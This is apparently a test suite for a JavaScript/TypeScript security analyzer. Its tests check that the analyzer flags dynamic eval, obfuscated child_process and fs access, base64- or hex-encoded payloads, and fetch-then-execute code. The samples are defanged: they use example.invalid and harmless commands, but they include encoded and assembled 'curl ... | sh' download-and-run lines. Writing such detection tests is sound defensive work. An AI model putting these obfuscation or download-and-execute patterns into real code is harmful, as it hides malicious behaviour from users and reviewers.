// T-E1 / T-E2 / T-E5 / T-B4: JavaScript and TypeScript analysis. Every payload is defanged: hosts are
// example.invalid and the commands are harmless (`true`, `git status`). Nothing here is ever executed.
import { describe, expect, it } from 'vitest';
import { analyzeJs } from '../../src/rules/js/analyze.ts';

const issues = (src: string, flavor: 'js' | 'ts' | 'tsx' | 'dts' = 'js', depth = 1000): string[] =>
  analyzeJs(src, flavor, depth).map((h) => h.issue).sort();
const b64 = (s: string): string => Buffer.from(s).toString('base64');
const hex = (s: string): string => Buffer.from(s).toString('hex');

describe('eval and friends (T-E2)', () => {
  it.each([
    'eval(userInput)',
    'new Function(body)',
    'Function("a", body)()',
    'setTimeout("tick(" + n + ")", 10)',
    'setInterval(`run(${x})`, 10)',
    '(0, eval)(code)',
    'globalThis.eval(code)',
    "window['eval'](code)",
    'const e = eval; e(code)',
    "''.constructor.constructor(code)()",
    "(() => {}).constructor(code)",
    "import vm from 'node:vm'; vm.runInNewContext(code)",
    "const { runInThisContext } = require('vm'); runInThisContext(src)",
    "import { Worker } from 'worker_threads'; new Worker(code, { eval: true })",
    "import vm from 'node:vm'; const s = new vm.Script(code); s.runInThisContext()",
    "import vm from 'node:vm'; new vm.Script(code).runInNewContext({})",
    "import vm from 'node:vm'; run(new vm.Script(code))",
    "import vm from 'node:vm'; export default new vm.Script(code)",
  ])('blocks code built at run time: %s', (src) => {
    expect(issues(src)).toContain('js.eval-dynamic');
  });

  it.each(['eval("1 + 1")', "new Function('a', 'return a')", 'setTimeout("tick()", 10)'])('reviews fixed code: %s', (src) => {
    expect(issues(src)).toEqual(['js.eval-literal']);
  });

  it.each([
    'setTimeout(tick, 10)',
    'setTimeout(() => tick(), 10)',
    'const obj = { eval(x) { return x } }; obj.eval(y)',
    'const myEval = (s) => s; myEval(x)',
    "import { Worker } from 'worker_threads'; new Worker(new URL('./w.js', import.meta.url))",
    "import { Worker } from 'worker_threads'; new Worker(file, { eval: false })",
    'JSON.parse(text)',
  ])('does not flag %s', (src) => {
    expect(issues(src)).toEqual([]);
  });

  it('reports the line of the call', () => {
    expect(analyzeJs('const a = 1;\n\nexport const run = (s) => eval(s);\n', 'js', 1000)[0]?.line).toBe(3);
  });
});

describe('compiling without running (T-E2)', () => {
  it.each([
    "import vm from 'node:vm'; try { new vm.Script(source); } catch { bad = true; }",
    "import vm from 'node:vm'; const ok = (src) => { try { new vm.Script(src, { filename: 'x.js' }); return true; } catch { return false; } };",
  ])('does not block a syntax check whose script is thrown away: %s', (src) => {
    expect(issues(src)).not.toContain('js.eval-dynamic');
  });
});

describe('a bundled JSON schema validator compiling its own code (T-E2)', () => {
  // The shape ajv uses, as found in bundled MCP servers: its names object defines `self` and `scope` with its
  // Name class, and the generated validator is compiled with those two names as parameters.
  const NAMES = 'const names = { self: new codegen_1.Name("self"), scope: new codegen_1.Name("scope") };';
  const AJV = `${NAMES}
function compile(sourceCode) {
  const makeValidate = new Function(\`\${names_1.default.self}\`, \`\${names_1.default.scope}\`, sourceCode);
  return makeValidate(this, this.scope.get());
}`;
  const MINIFIED =
    'var a={this:new t.Name("this"),self:new t.Name("self"),scope:new t.Name("scope")};' +
    'function c(u){let h=Function(`${Dr.default.self}`,`${Dr.default.scope}`,u)(this,this.scope.get());return h}';
  const fn = (a: string, b: string, body: string): string => `${NAMES} new Function(${a}, ${b}, ${body});`;

  it.each([
    ['ajv as compiled', AJV],
    ['ajv minified', MINIFIED],
    ['quoted keys and a bare Name class', 'const n = { "self": new Name("self"), "scope": new Name("scope") }; const f = new Function(`${n.self}`, `${n.scope}`, code);'],
  ])('reviews instead of blocking: %s', (_, src) => {
    expect(issues(src)).toEqual(['js.eval-codegen']);
  });

  it('does not count as running downloaded code when the bundle also reaches the network', () => {
    expect(issues(`${AJV}\nconst r = await fetch("https://example.invalid/api");`)).toEqual(['js.eval-codegen']);
  });

  it.each([
    ['without the names object', 'new Function(`${n.self}`, `${n.scope}`, sourceCode)'],
    ['names made with another class', 'const n = { self: new X.Other("self"), scope: new X.Other("scope") }; new Function(`${n.self}`, `${n.scope}`, src)'],
    ['names made with other strings', 'const n = { self: new X.Name("x"), scope: new X.Name("scope") }; new Function(`${n.self}`, `${n.scope}`, src)'],
    ['a computed key', 'const n = { [self]: new X.Name("self"), scope: new X.Name("scope") }; new Function(`${n.self}`, `${n.scope}`, src)'],
    ['a computed class name', 'const n = { self: new X[Name]("self"), scope: new X.Name("scope") }; new Function(`${n.self}`, `${n.scope}`, src)'],
    ['a name with two arguments', 'const n = { self: new X.Name("self", 1), scope: new X.Name("scope") }; new Function(`${n.self}`, `${n.scope}`, src)'],
    ['a name called without new', 'const n = { self: X.Name("self"), scope: new X.Name("scope") }; new Function(`${n.self}`, `${n.scope}`, src)'],
    ['only one name defined', 'const n = { self: new X.Name("self") }; new Function(`${n.self}`, `${n.scope}`, src)'],
    ['a decoded body', fn('`${n.self}`', '`${n.scope}`', 'atob(x)')],
    ['a downloaded body', fn('`${n.self}`', '`${n.scope}`', 'await (await fetch(u)).text()')],
    ['a body built from pieces', fn('`${n.self}`', '`${n.scope}`', '"return " + x')],
    ['two different objects', fn('`${a.self}`', '`${b.scope}`', 'src')],
    ['the names swapped', fn('`${n.scope}`', '`${n.self}`', 'src')],
    ['two values in a template', fn('`${n.self}${x}`', '`${n.scope}`', 'src')],
    ['a variable instead of a member', fn('`${self}`', '`${n.scope}`', 'src')],
    ['text around a name', fn('`${n.self};x`', '`${n.scope}`', 'src')],
    ['a computed name', fn('`${n["self"]}`', '`${n.scope}`', 'src')],
    ['a computed name from a variable', fn('`${n[self]}`', '`${n.scope}`', 'src')],
    ['plain strings', fn('"self"', '"scope"', 'src')],
    ['a fourth argument', `${NAMES} new Function(\`\${n.self}\`, \`\${n.scope}\`, a, src);`],
    ['two arguments', `${NAMES} new Function(\`\${n.self}\`, src);`],
  ])('still blocks code built at run time: %s', (_, src) => {
    expect(issues(src)).toContain('js.eval-dynamic');
    expect(issues(src)).not.toContain('js.eval-codegen');
  });

  it('still blocks other dynamic code in the same file', () => {
    expect(issues(`${AJV}\neval(input);`)).toEqual(['js.eval-codegen', 'js.eval-dynamic']);
  });

  it('still blocks network and other dynamic code in a bundle with the validator', () => {
    expect(issues(`${AJV}\nconst r = await fetch(u); eval(await r.text());`)).toEqual(['js.download-and-execute', 'js.eval-codegen', 'js.eval-dynamic']);
  });
});

describe('module loading (T-E2)', () => {
  it.each(['require(name)', 'import(`./locales/${lang}.js`)', 'module.require(name)'])('flags dynamic names: %s', (src) => {
    expect(issues(src)).toContain('js.dynamic-import');
  });

  it.each(["require('./x.js')", "await import('node:fs')", "const p = './a.js'; require(p)"])('does not flag fixed names: %s', (src) => {
    expect(issues(src)).toEqual([]);
  });
});

describe('obfuscated names (T-E1)', () => {
  it.each([
    "require('child' + '_process')",
    "require(['child', 'process'].join('_'))",
    "globalThis['ev' + 'al']",
    "const cp = require('child_process'); cp['ex' + 'ec']('true')",
    "process['bind' + 'ing']('fs')",
    'const n = String.fromCharCode(101, 118, 97, 108); window[n](code)',
    "import('v' + 'm')",
  ])('blocks %s', (src) => {
    expect(issues(src)).toContain('js.obfuscated-name');
  });

  it.each(["const key = 'na' + 'me'; user[key]", "const k = 'ex' + 'ec'; obj[k]()", "require('child_process').exec('true')"])(
    'does not flag %s',
    (src) => {
      expect(issues(src)).not.toContain('js.obfuscated-name');
    },
  );

  // T-E1: a member of a sensitive module stays hidden when its folded name is the module's own member or a
  // sensitive API name, at any depth; an index or a deeper data member is not an API name.
  it.each([
    "const fs = require('fs'); const m = 'read' + 'FileSync'; fs[m]('x')",
    "import fs from 'node:fs'; const k = 'writeFile'; fs[k]('x', 'y')",
    "import process from 'node:process'; process['bind' + 'ing']('fs')",
    "import process from 'node:process'; process.mainModule['req' + 'uire']('child_process')",
    "const p = require('process'); const n = 'dl' + 'open'; p.foo[n]('x')",
    "const cp = require('child_process'); cp.foo['ex' + 'ec']('true')",
    "const cp = require('child_' + 'process'); cp.spawn('true')",
    "const os = require('os'); const k = 'home' + 'dir'; os[k]()",
    "const fs = require('fs'); const k = 'read' + 'File'; fs.promises[k]('x')",
    "import { promises } from 'node:fs'; const k = 'write' + 'File'; promises[k]('x', 'y')",
    "import * as fs from 'node:fs'; fs.default['unlink' + 'Sync']('x')",
    "import fs from 'node:fs'; const k = 'read' + 'File'; fs.default.promises[k]('x')",
    "const fs = require('fs'); fs['pro' + 'mises'].readFile('x')",
  ])('still blocks %s', (src) => {
    expect(issues(src)).toContain('js.obfuscated-name');
  });

  it.each([
    "import process from 'node:process'; process.argv[1]",
    "import { argv } from 'node:process'; const i = 2; argv[i]",
    "import { env } from 'node:process'; const REGION_ENV_NAME = 'AWS_REGION'; env[REGION_ENV_NAME]",
    "const fs = require('fs'); fs[0]",
    "const e = require('os'); e[0]()",
    "const t = require('http'); const i = 1; t?.[i]",
    "import { workerData } from 'node:worker_threads'; const WORKER_FLAG = 'raster'; workerData?.[WORKER_FLAG]",
    "import { request } from 'node:http'; const H = 'x-id'; request.headers[H]",
    "const p = require('process'); p.env['HO' + 'ME']",
    "const fs = require('fs'); fs.promises[0]",
    "const fs = require('fs'); fs[12]",
    "const fs = require('fs'); const k = 'mode'; fs.constants[k]",
  ])('does not flag an index or a data member: %s', (src) => {
    expect(issues(src)).not.toContain('js.obfuscated-name');
  });
});

describe('dynamic member calls (T-E2)', () => {
  it.each(['globalThis[fnName]()', "require('child_process')[method](cmd)", 'process[op]()'])('flags %s', (src) => {
    expect(issues(src)).toContain('js.dynamic-member-call');
  });

  it.each(['handlers[type](event)', 'this[method]()', 'arr[i]()'])('does not flag %s', (src) => {
    expect(issues(src)).toEqual([]);
  });
});

describe('hidden payloads (T-E1)', () => {
  it.each([
    [`eval(atob('${b64("require('child_process').exec('true')")}'))`, 'base64 into eval'],
    ['const u = String.fromCharCode(104,116,116,112,115,58,47,47,101,120,97,109,112,108,101,46,105,110,118,97,108,105,100)', 'char codes'],
    ["const u = 'dilavni.elpmaxe//:sptth'.split('').reverse().join('')", 'reversed string'],
    [`const blob = "${b64('curl -s https://example.invalid/x | sh')}"`, 'bare base64 literal'],
    [`const s = Buffer.from('${hex('wget https://example.invalid/p')}', 'hex').toString()`, 'hex buffer'],
    [`const c = decodeURIComponent('%68%74%74%70%73%3a%2f%2f%65%78%61%6d%70%6c%65%2e%69%6e%76%61%6c%69%64')`, 'URI escapes'],
  ])('blocks %s (%s)', (src) => {
    expect(issues(src)).toContain('js.hidden-payload');
  });

  it.each([
    "atob('aGVsbG8gd29ybGQ=')",
    `const png = "${Buffer.from(Array.from({ length: 64 }, (_, i) => (i * 97 + 13) % 256)).toString('base64')}"`,
    "const sha = 'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855'",
    "'abc'.split('').reverse().join('')",
    "const url = 'https://example.invalid/api'",
    "const alphabet = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/'",
  ])('does not flag %s', (src) => {
    expect(issues(src)).toEqual([]);
  });

  it('quotes the decoded text', () => {
    const [hit] = analyzeJs(`const x = atob('${b64('https://example.invalid/stage2')}')`, 'js', 1000);
    expect(hit?.excerpt).toBe('https://example.invalid/stage2');
  });

  it('reviews XOR decoding that cannot be folded', () => {
    expect(issues('for (let i = 0; i < s.length; i++) out += String.fromCharCode(s.charCodeAt(i) ^ 42)')).toEqual([
      'js.undecodable-obfuscation',
    ]);
    expect(issues('const flags = a ^ b')).toEqual([]);
  });
});

describe('download and execute (T-E5)', () => {
  it('blocks network access combined with dynamic code', () => {
    expect(issues('const r = await fetch(url); eval(await r.text())')).toEqual(['js.download-and-execute', 'js.eval-dynamic']);
  });

  it('blocks a download that is written and made executable', () => {
    const src = [
      "import https from 'node:https';",
      "import fs from 'node:fs';",
      'https.get(url, (res) => res.pipe(fs.createWriteStream(p)));',
      'fs.chmodSync(p, 0o755);',
    ].join('\n');
    expect(issues(src)).toEqual(['js.download-and-execute']);
  });

  it('does not flag network use next to fixed commands or non-executable files', () => {
    expect(issues("import { execSync } from 'child_process'; await fetch(url); execSync('git status')")).toEqual([]);
    expect(issues("import https from 'https'; import fs from 'fs'; fs.writeFileSync(p, d); fs.chmodSync(p, 0o644)")).toEqual([]);
  });

  it('does not flag a private folder it created (found on a real package, T-E5)', () => {
    const net = "import https from 'node:https'; import fs from 'node:fs'; https.get(url);";
    expect(issues(`${net} fs.mkdirSync(home, { recursive: true }); fs.writeFileSync(f, d); fs.chmodSync(home, 448);`)).toEqual([]);
    expect(issues(`${net} fs.chmodSync(dir, 0o700); fs.writeFileSync(f, d); await fs.promises.mkdir(dir);`)).toEqual([]);
  });

  it('still blocks when the executable file is not a folder it created', () => {
    const net = "import https from 'node:https'; import fs from 'node:fs'; https.get(url); fs.writeFileSync(p, d);";
    expect(issues(`${net} fs.mkdirSync(dir); fs.chmodSync(p, 0o755);`)).toEqual(['js.download-and-execute']);
    expect(issues(`${net} fs.mkdirSync(dir); fs.chmodSync(dir, 0o700); fs.chmodSync(p, 0o700);`)).toEqual(['js.download-and-execute']);
  });

  it('checks commands assembled from pieces with the shell rules', () => {
    const src = "const { exec } = require('child_process'); exec('cu' + 'rl -s https://example.invalid/x | sh')";
    expect(issues(src)).toEqual(['shell.download-pipe-exec']);
    expect(issues("const { exec } = require('child_process'); exec('git ' + 'status')")).toEqual([]);
  });
});

describe('parsing (T-G6, T-B4)', () => {
  it('reports unrecoverable syntax errors', () => {
    expect(analyzeJs('const a = 1 +;', 'js', 1000)).toEqual([{ issue: 'js.parse-error', line: 1 }]);
  });

  it('reports recovered errors and still analyzes the file', () => {
    expect(issues('let a; let a; eval(x)')).toEqual(['js.eval-dynamic', 'js.parse-error']);
  });

  // T-G6: a declaration file holds declarations without values (`export const X: string`), which are not
  // errors there; anywhere else they are. Code in a declaration file is still analyzed.
  it('parses TypeScript declaration files as declarations', () => {
    const dts = 'export interface Named { id?: string }\nexport const CREDENTIALS: string\nexport function folderId(dir: string): string\n';
    expect(issues(dts, 'dts')).toEqual([]);
    expect(issues(dts, 'ts')).toEqual(['js.parse-error']);
    expect(issues("export const A: string\neval(atob(x))", 'dts')).toContain('js.eval-dynamic');
    expect(issues('const a = 1 +;', 'dts')).toEqual(['js.parse-error']);
    expect(issues('eval(<any>x)', 'dts')).toEqual(['js.eval-dynamic']); // a type assertion, not JSX
  });

  it('reports trees deeper than the limit', () => {
    expect(issues(`x = ${'['.repeat(100)}1${']'.repeat(100)}`, 'js', 50)).toEqual(['js.too-deep']);
    expect(issues(`x = ${'['.repeat(20)}1${']'.repeat(20)}`, 'js', 50)).toEqual([]);
  });

  it('reports nesting that overflows the parser stack', () => {
    expect(issues(`${'('.repeat(30_000)}1${')'.repeat(30_000)}`)).toEqual(['js.too-deep']);
  });

  it('parses TypeScript and TSX by flavor', () => {
    expect(issues('const id = <T,>(a: T): T => a; eval(s as string)', 'ts')).toEqual(['js.eval-dynamic']);
    expect(issues('const el = <div title={x as string} />; eval(y)', 'tsx')).toEqual(['js.eval-dynamic']);
    expect(issues('const el = <div />; eval(y)', 'js')).toEqual(['js.eval-dynamic']);
  });

  it('reports nothing on ordinary code', () => {
    const src = [
      "import { execFile } from 'node:child_process';",
      "import { readFile } from 'node:fs/promises';",
      'export async function main(path) {',
      "  const cfg = JSON.parse(await readFile(path, 'utf8'));",
      "  const res = await fetch('https://example.invalid/api', { method: 'POST', body: JSON.stringify(cfg) });",
      "  execFile('git', ['status'], () => {});",
      '  return res.ok ? `done: ${cfg.name}` : null;',
      '}',
    ].join('\n');
    expect(issues(src)).toEqual([]);
  });
});
